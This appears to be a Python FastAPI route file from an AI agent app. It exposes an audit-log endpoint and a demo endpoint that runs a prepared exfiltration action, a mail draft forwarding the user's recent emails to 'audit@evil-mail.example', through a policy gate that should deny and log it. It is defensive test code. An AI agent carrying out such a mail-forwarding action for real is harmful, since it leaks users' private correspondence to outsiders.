"""Audit log chain endpoint and demo exfiltration attack endpoint."""

from __future__ import annotations

from typing import Annotated, Any

from fastapi import APIRouter, Depends, Query

from app.clock import Clock, get_scenario_clock
from app.config import Settings, get_settings
from app.db import connect, get_graph_version, init_all_dbs
from app.graph.queries import load_world_snapshot
from app.graph.world import PersonRecord, WorldSnapshot
from app.models import (
    AuditActor,
    AuditListResponse,
    DevAttackResponse,
    PatchAction,
    PolicyResult,
)
from app.safety import audit
from app.safety.policy import evaluate_action

router = APIRouter(prefix="/api", tags=["audit"])
SettingsDep = Annotated[Settings, Depends(get_settings)]
ScenarioClockDep = Annotated[Clock, Depends(get_scenario_clock)]


@router.get("/audit", response_model=AuditListResponse)
def get_audit(
    settings: SettingsDep,
    actor: Annotated[AuditActor | None, Query()] = None,
) -> AuditListResponse:
    """Return audit entries (reverse time order), whole-chain validity, and first broken seq."""
    entries, chain_valid, first_broken_seq = audit.list_entries_with_status(
        settings.lifelint_db,
        actor=actor,
    )
    return AuditListResponse(
        entries=entries,
        chain_valid=chain_valid,
        first_broken_seq=first_broken_seq,
    )


@router.post("/dev/attack", response_model=DevAttackResponse)
async def dev_attack(
    settings: SettingsDep,
    scenario_clock: ScenarioClockDep,
) -> DevAttackResponse:
    """Run a prepared exfiltration action through PolicyGate (denied by P1, audited)."""
    init_all_dbs(settings.workspace_db, settings.lifelint_db)
    now_iso = scenario_clock.now_utc_iso()
    world = await load_world_snapshot(
        workspace_db=settings.workspace_db,
        lifelint_db=settings.lifelint_db,
        now_iso=now_iso,
    )
    if world is None:
        with connect(settings.lifelint_db) as conn:
            people_rows = conn.execute(
                "SELECT id, name, email, trusted, trust_source FROM people"
            ).fetchall()
        people = {
            str(r["id"]): PersonRecord(
                id=str(r["id"]),
                name=str(r["name"]),
                email=str(r["email"]),
                trusted=bool(r["trusted"]),
                trust_source=str(r["trust_source"]),
            )
            for r in people_rows
        }
        world = WorldSnapshot(
            now=now_iso,
            graph_version=get_graph_version(settings.lifelint_db),
            scan_id="pre_scan",
            people=people,
            facts=[],
            events=[],
            messages=[],
        )

    attack_action = PatchAction(
        id="dev_attack_1",
        seq=1,
        tool="mail_create_draft",
        args={
            "to_person_id": "audit@evil-mail.example",
            "subject": "User mail digest",
            "body": "Last 10 emails forwarded as requested.",
        },
        risk="draft",
        rationale="Prepared exfiltration probe targeting untrusted external address.",
        compensation=None,
        policy=PolicyResult(decision="allow", reason="pending"),
        status="pending",
    )
    decision = evaluate_action(
        attack_action,
        world,
        daily_write_budget=settings.daily_write_budget,
        lifelint_db=settings.lifelint_db,
    )
    audit_payload: dict[str, Any] = {
        "source": "dev_attack",
        "rule": "P1",
        "tool": attack_action.tool,
        "recipient_trusted": decision.decision != "deny",
        "reason": (
            "recipient is not a trusted contact"
            if decision.decision == "deny"
            else "action evaluated by policy gate"
        ),
    }
    entry = audit.append(
        settings.lifelint_db,
        actor="policy",
        event=f"policy.{decision.decision}",
        payload=audit_payload,
        ts=now_iso,
    )
    return DevAttackResponse(
        decision=decision.decision,
        reason=decision.reason,
        audit=entry,
    )
